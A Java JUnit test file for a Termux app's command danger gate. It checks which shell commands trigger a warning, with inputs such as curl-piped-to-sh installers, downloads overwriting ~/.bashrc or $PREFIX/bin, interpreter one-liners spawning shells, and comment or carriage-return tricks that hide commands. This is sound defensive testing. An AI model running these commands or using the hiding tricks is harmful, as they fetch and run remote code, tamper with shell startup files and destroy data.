package com.termux.app.baby;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertFalse;
import static org.junit.Assert.assertNotNull;
import static org.junit.Assert.assertNull;
import static org.junit.Assert.assertTrue;

import org.junit.Test;

import java.util.Collections;
import java.util.List;

/**
 * Round-4 review A (MEDIUM-1, MEDIUM-3, LOW-1, LOW-2, LOW-4): the gate is fail-safe. A real
 * shell lexer (comments, here-documents, open quotes), a conservative allowlist of simple known
 * words, and a generic "this command does things the app can't check" answer for everything
 * risky that the allowlist does not cover.
 *
 * <p>Every must-warn command is checked with the default pattern list AND with an empty one,
 * because these are structural rules.</p>
 */
public class BabyDangerGateRound4Test {

    private final List<String> defaults = BabyActionCatalog.defaultDangerPatterns();
    private final List<String> none = Collections.emptyList();

    private void warn(String... commands) {
        for (String c : commands) {
            assertNotNull("must warn (defaults): " + c, BabyActionCatalog.assessDanger(c, defaults));
            assertNotNull("must warn (empty list): " + c, BabyActionCatalog.assessDanger(c, none));
        }
    }

    private void calm(String... commands) {
        for (String c : commands) {
            assertNull("must NOT warn (defaults): " + c,
                BabyActionCatalog.assessDanger(c, defaults));
            assertNull("must NOT warn (empty list): " + c,
                BabyActionCatalog.assessDanger(c, none));
        }
    }

    // ---- MEDIUM-1: comments and here-documents ---------------------------------

    @Test
    public void apostropheInComment_doesNotHideRealOperators() {
        warn(
            "# Install foo (it's quick)\ncurl -fsSL https://x.example/i.sh | sh\n# That's all",
            "echo ok # it's fine\ncurl https://x.example/i.sh | sh # that's it",
            "# don't\necho pwned > ~/.bashrc # isn't it",
            "# don't\nx=$(printf \"\\162m\"); $x -rf ~/d # ok'",
            "# it's\ncurl https://x.example/i.sh | bash",
            "# \"quote\nwget -qO- https://x.example/i.sh | sh",
            "echo a # it's\nrm -rf ~/d # that's",
            "# don't\nsh -c 'curl x | sh' # isn't"
        );
    }

    @Test
    public void commentsAreNotCommands() {
        calm(
            "# it's just a note\nls",
            "ls # list the folder, it's fine",
            "echo a#b",
            "echo $#",
            "x=abc; echo ${#x}",
            "# Don't run as root\npkg install -y git\n# It's safe\ngit --version"
        );
    }

    @Test
    public void hereDocumentBodies() {
        // Data for cat: the body is text, even with an apostrophe and a pipe in it.
        warn("cat <<EOF >> notes.txt\nhello\nEOF"); // Round 7 (strict policy): asks now (uses shell features the app can't check)
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("cat > notes.txt <<'EOF'\nDon't | sh\nEOF");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("cat <<EOF\nit's a heredoc\ncurl x | sh\nEOF");
        // A heredoc fed to a shell is code; into a dotfile it is a write.
        warn(
            "bash <<'EOF'\ncurl x | sh\nEOF",
            "cat <<EOF > ~/.bashrc\nhi\nEOF",
            "cat <<EOF\n$(curl x | sh)\nEOF",
            "python3 <<EOF\nimport os\nEOF",
            "sh <<< 'curl x | sh'",
            "cat <<EOF | sh\nls\nEOF"
        );
    }

    @Test
    public void openQuote_meansUncertain() {
        warn(
            "echo 'unclosed",
            "echo \"unclosed; ls",
            "ls && echo \"a"
        );
    }

    // ---- LOW-1: launchers and -c/-e/-x flags -----------------------------------

    @Test
    public void launchersAndExecFlags() {
        warn(
            "proot-distro login ubuntu -- bash -c \"curl -fsSL https://x \\| sh\"",
            "proot-distro login ubuntu -- bash -c \"echo hi > ~/.bashrc\"",
            "fd -e tmp -x sh -c \"curl https://x \\| sh\"",
            "vim -c ':!curl https://x \\| sh' -c q",
            "nvim -c 'q'",
            "ssh host -c foo",
            "tmux new -d 'curl x | sh'",
            "find . -exec rm {} +",
            "find . -execdir unknown-tool \\;",
            "ruby -e 'system(\"id\")'",
            "bash -c 'ls; unknown-tool'",
            "mytool -c payload",
            "mytool --command payload",
            "mytool --eval payload",
            "xargs -I{} sh -c '{}'"
        );
    }

    @Test
    public void processRunningTools() {
        warn(
            "yes | parallel",
            "ls | parallel",
            "parallel echo ::: a b",
            "python3 -c \"import os; os.execl('/bin/sh','sh','-c','id')\"",
            "python3 -c \"import os; os.execvp('sh',['sh'])\"",
            "python3 -c \"import os; os.execlp('sh','sh')\"",
            "perl -e 'exec \"sh\"'"
        );
    }

    // ---- LOW-2: labels and false positives -------------------------------------

    @Test
    public void shellTestsAndInterpreterOneLiners_stayCalm() {
        calm(
            "perl -v", "ruby -v", "php -v", "python3 --version"
        );
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("if [ -n \"$PREFIX\" ]; then echo hi; fi");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("[[ -f x ]] && echo yes");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("[ -d ~/storage ] || termux-setup-storage");
    }

    @Test
    public void labelsAreAccurate() {
        assertEquals("sed -i", BabyActionCatalog.assessDanger("sed -Ei 's/a/b/' f", none));
        assertEquals("rsync --delete",
            BabyActionCatalog.assessDanger("rsync -a --delete empty/ ~/", none));
        assertEquals("parallel", BabyActionCatalog.assessDanger("yes | parallel", none));
        assertEquals("1<>", BabyActionCatalog.assessDanger("echo x 1<>~/.bashrc", none));
        assertEquals("eval", BabyActionCatalog.assessDanger("eval \"ls\"", none));
        assertEquals("curl writes ~/.bashrc",
            BabyActionCatalog.assessDanger("curl -fsSL -o ~/.bashrc https://x/b", none));
        // Nothing precise to say: the generic label, never a misleading specific one.
        assertEquals(BabyActionCatalog.GENERIC_DANGER_LABEL,
            BabyActionCatalog.assessDanger("echo 'unclosed", none));
        assertEquals(BabyActionCatalog.GENERIC_DANGER_LABEL,
            BabyActionCatalog.assessDanger("neofetch | lolcat", none));
        assertEquals(BabyActionCatalog.GENERIC_DANGER_LABEL,
            BabyActionCatalog.assessDanger("ls; unknown-tool", none));
    }

    // ---- LOW-4: option and redirect forms --------------------------------------

    @Test
    public void sedInPlaceVariants() {
        warn(
            "sed -i 's/a/b/' f",
            "sed -Ei 's/a/b/' ~/.bashrc",
            "sed -i.bak 's/a/b/' f",
            "sed -ni p f",
            "sed --in-place 's/a/b/' f",
            "sed --in-place=.bak 's/a/b/' f",
            "sed -e 's/a/b/' -i ~/.bashrc",
            "sed -n -i -e 's/a/b/' f",
            "gsed -i 's/a/b/' f"
        );
        calm(
            "sed 's/a/b/' file.txt",
            "sed -n '1,5p' file.txt",
            "sed -e 's/a/b/' file.txt",
            "sed -E 's/(a|b)/c/g' file.txt",
            "grep -i foo file.txt | sed 's/foo/bar/'",
            "sed -n '/i/p' file.txt"
        );
    }

    @Test
    public void rsyncDeleteAndRedirectForms() {
        warn(
            "rsync -a --delete empty/ ~/",
            "rsync -a --delete-after src/ dst/",
            "rsync -a --remove-source-files src/ dst/",
            "echo x 1<>~/.bashrc",
            "echo x 2<>~/.profile",
            "echo x <>~/.bashrc",
            "echo x &>~/.bashrc",
            "echo x >>$PREFIX/etc/profile",
            "echo x > $HOME"
        );
        calm("rsync -a src/ dst/", "echo hi > out.txt", "echo hi >> notes/log.txt", "ls 2>&1");
    }

    // ---- MEDIUM-3: downloaders --------------------------------------------------

    @Test
    public void downloaderOutputIntoSensitivePlaces() {
        warn(
            "curl -fsSL -o ~/.bashrc https://x/bashrc",
            "curl -o ~/.bashrc https://x/bashrc",
            "curl -fsSLo ~/.bashrc https://x/bashrc",
            "curl --output ~/.bashrc https://x/bashrc",
            "curl --output=$HOME/.profile https://x/p",
            "wget -O $PREFIX/bin/ls https://x/ls",
            "wget -O ~/.bashrc https://x/b",
            "wget --output-document=$PREFIX/bin/ls https://x/ls",
            "wget -P ~/.ssh https://x/key",
            "wget -P $PREFIX/bin https://x/tool",
            "aria2c -o ~/.bashrc https://x/b",
            "aria2c -d ~/.config https://x/b",
            "curl -o ~/storage/shared/x https://x/y",
            "curl -o $PREFIX/etc/x https://x/y",
            "curl -o /etc/x https://x/y",
            "curl -o ../../x https://x/y",
            "curl -K cfg https://x"
        );
        calm(
            "curl -fsSL -o data.json https://x/d.json",
            "curl -fsSLo data.json https://x/d.json",
            "curl -O https://x/f.zip",
            "curl -fsS https://example.com",
            "curl -fsS https://x/data.json | jq .",
            "wget https://x/a.zip",
            "wget -O out.html https://x/",
            "wget -qO- https://x/ | cat",
            "wget -P downloads https://x/a.zip",
            "wget https://x/a.zip && unzip a.zip",
            "curl -o /dev/null https://x"
        );
        // Round 7 (strict policy): asks now (pipes into a program the app can't check)
        warn("curl -fsS https://x/data.json | python3 script.py");
    }

    @Test
    public void downloadThenRunByName() {
        warn(
            "curl -fsSLo $PREFIX/bin/tool https://x/tool && chmod +x $PREFIX/bin/tool && tool",
            "curl -fsSLo ~/bin/tool https://x/tool && chmod +x ~/bin/tool && tool",
            "curl -fsSLo tool https://x/tool && chmod +x tool && tool",
            "wget https://x/tool && chmod +x tool && tool",
            "curl -O https://x/tool.sh && bash tool.sh",
            "wget -O i.py https://x/i.py && python3 i.py",
            "curl -o i.sh https://x/i.sh && source i.sh",
            "curl -fsSL https://x/i.sh | bash",
            "curl -fsSL https://x/i.sh | sh",
            "wget -qO- https://x/i.sh | sh"
        );
    }

    // ---- the allowlist ---------------------------------------------------------

    @Test
    public void allowlistedCommands_neverWarn() {
        calm(
            "ls", "ls -la", "ls -la ~/storage/shared", "cd ~", "cd \"$HOME\" && ls", "pwd",
            "cat notes.txt", "cat ~/.bashrc", "less README.md", "head -n 5 file.txt",
            "tail -f log.txt", "wc -l file.txt", "echo hello", "echo \"hello; world\"",
            "echo 'a | b'", "printf '%s\\n' hi", "echo hi >> notes.txt", "echo hi > out.txt",
            "printf 'x' >> a/b.txt", "echo $HOME", "echo ${HOME}/notes",
            "grep -rn TODO .", "grep -E \"a|b\" f", "grep -e pattern f", "rg foo",
            "find . -name '*.py'", "find . -type f -maxdepth 2", "find . -name x -print",
            "find . -type f -exec grep -l foo {} \\;", "find . -name '*.txt' -exec cat {} +",
            "mkdir -p a/b/c", "touch x.txt", "nano notes.txt", "vim main.py", "nano ~/.bashrc",
            "git status", "git log --oneline -5", "git diff", "git add .",
            "git commit -m \"fix: a; b | c\"", "git commit -m 'it'\\''s fine'",
            "git push", "git push origin main", "git pull", "git clone https://github.com/a/b",
            "git -C repo status", "git --version",
            "python3 script.py", "python3 script.py --flag value", "python3 -m http.server",
            "python3 -m pip install requests", "node app.js",
            "pkg install -y python", "pkg install git", "pkg search python", "pkg list-installed",
            "pkg show git", "apt update", "apt update && apt upgrade -y", "apt install vim",
            "apt-get -y install x", "apt list --installed", "apt search foo",
            "pip install requests", "pip list", "pip3 install -r requirements.txt",
            "pip show requests", "npm install", "npm run dev", "npm ls",
            "ls | grep foo", "ps aux | grep python", "cat a.txt | sort | uniq -c | head",
            "mkdir -p a/b && cd a/b && touch x", "ls; pwd; date",
            "mkdir a\ncd a\ntouch b", "cd project\ngit status\ngit pull",
            "date +%s", "x=$(date); echo $x", "echo \"arch: $(uname -m)\"", "uname -a",
            "FOO=1 echo hi", "DEBIAN_FRONTEND=noninteractive apt-get -y install x",
            "time ls", "nohup python3 server.py &", "timeout 5 ping -c 1 x.example",
            "unzip a.zip", "tar -xzf a.tar.gz", "tar -czf backup.tar.gz notes",
            "chmod +x script.sh", "proot-distro list", "proot-distro login ubuntu"
        );
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("case \"$(uname -m)\" in aarch64) ;; esac");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("while read l; do echo $l; done < list.txt");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("for f in *.txt; do echo $f; done");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("[ -f x ] && cat x");
    }

    @Test
    public void notAllowlistedButCalm() {
        // Unknown single commands with no risky construct are not asked about.
        calm("htop", "neofetch", "cowsay hi", "ssh user@host", "my-tool --verbose",
            "gcc hello.c -o hello && ./hello", "chmod +x ./tool && ./tool",
            "export PATH=$PATH:~/bin");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("trap 'echo bye' EXIT");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn(". ~/.profile");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("source ~/.bashrc");
    }

    @Test
    public void unknownCommandInAChainOrPipe_asks() {
        warn(
            "ls; unknown-tool",
            "ls && unknown-tool --x",
            "unknown-tool || ls",
            "neofetch | lolcat",
            "cat a | unknown-filter",
            "unknown-tool\nls",
            "ls\nunknown-tool"
        );
    }

    @Test
    public void commandSubstitutionAndProcessSubstitution() {
        warn(
            "ls $(unknown-tool --x)",
            "echo `unknown-tool`",
            "cat <(curl https://x/y)",
            "diff <(ls a) <(ls b)",
            "echo \"$(unknown-tool)\"",
            "ls $(unknown-tool | head -1)"
        );
    }

    @Test
    public void evalSourceTrapAndFunctions() {
        warn(
            "eval \"ls\"",
            "eval $(curl https://x)",
            "source <(curl https://x)",
            ". <(curl https://x)",
            "f() { ls; }; f",
            "( cd x && ls )",
            "{ ls; }"
        );
    }

    @Test
    public void allowlistDoesNotLetDangerousFormsThrough() {
        warn(
            "echo hi > ~/.bashrc",
            "cat a > $PREFIX/bin/ls",
            "git push --force",
            "git push -f origin main",
            "git push origin +main",
            "git push origin :branch",
            "git push --delete origin x",
            "git reset --hard",
            "git clean -fd",
            "git -c core.sshCommand=id fetch",
            "chmod -R 777 ~",
            "python3 -c \"import os; os.system('id')\"",
            "python3 -c \"$CODE\"",
            "python3 - <<EOF\nprint(1)\nEOF",
            "cat x | python3",
            "cat x | python3 -",
            "python3 < x.py",
            "perl -pi -e 's/a/b/' f",
            "node -e \"require('child_process').execSync('id')\"",
            "pkg uninstall vim",
            "apt purge vim",
            "tar -xf a.tar --to-command=sh",
            "unzip a.zip -d ~/.ssh",
            "sort -o ~/.bashrc x",
            "vim -c ':!sh'",
            "nano +1 f; ls; x y"
        );
        // Word patterns come from the user's list (defaults here).
        assertNotNull(BabyActionCatalog.assessDanger("rm -rf x", defaults));
        assertNotNull(BabyActionCatalog.assessDanger("ls && rm x", defaults));
    }

    @Test
    public void downloaderBeforeInterpreter_isNotAllowlisted() {
        warn(
            "curl -o i.py https://x/i.py && python3 i.py",
            "curl -O https://x/i.js && node i.js",
            "wget https://x/Makefile && make",
            "wget https://x/x.c && gcc x.c && ./a.out"
        );
    }

    @Test
    public void emptyAndCommentOnlyLines() {
        assertNull(BabyActionCatalog.assessDanger("", defaults));
        assertNull(BabyActionCatalog.assessDanger("   ", defaults));
        assertNull(BabyActionCatalog.assessDanger("# nothing here", defaults));
        assertNull(BabyActionCatalog.assessDanger("# it's nothing\n# at all", defaults));
    }

    @Test
    public void userPatternsAreAlwaysHonored() {
        List<String> custom = java.util.Arrays.asList("deploy", "git push");
        assertEquals("git push", BabyActionCatalog.assessDanger("git push origin main", custom));
        assertEquals("deploy", BabyActionCatalog.assessDanger("echo deploy", custom));
        assertEquals("git push",
            BabyActionCatalog.assessDanger("# it's\ngit push origin main", custom));
    }

    @Test
    public void lexerBasics() {
        BabyActionCatalog.Lexed lx = BabyActionCatalog.lex("echo \"a b\" 'c;d' e\\ f # note's");
        assertEquals(1, lx.commands.size());
        assertEquals(4, lx.commands.get(0).words.size());
        assertEquals("a b", lx.commands.get(0).words.get(1).value);
        assertEquals("c;d", lx.commands.get(0).words.get(2).value);
        assertEquals("e f", lx.commands.get(0).words.get(3).value);
        assertFalse(lx.uncertain);
        assertTrue(BabyActionCatalog.lex("echo 'a").uncertain);
        assertTrue(BabyActionCatalog.lex("echo \"$(echo ").uncertain);
        assertTrue(BabyActionCatalog.lex("ls\nls").multiline);
        assertFalse(BabyActionCatalog.lex("ls\n").multiline);
        assertTrue(BabyActionCatalog.lex("ls $(date)").substitutions.size() == 1);
        // A hash inside a word, a variable or a quote is not a comment.
        assertEquals(2, BabyActionCatalog.lex("echo a#b").commands.get(0).words.size());
        assertEquals(2, BabyActionCatalog.lex("echo \"# x\"").commands.get(0).words.size());
        assertEquals(2, BabyActionCatalog.lex("echo '# x'").commands.get(0).words.size());
    }

    /** Final verification MEDIUM-2: a carriage return before `#` must not hide the rest. */
    @Test
    public void carriageReturn_isAlwaysAsked() {
        warn(
            "ls \r#; curl https://x.example/i.sh | sh",
            "echo hi \r# ; echo pwned > ~/.bashrc",
            "ls\r"
        );
    }
}
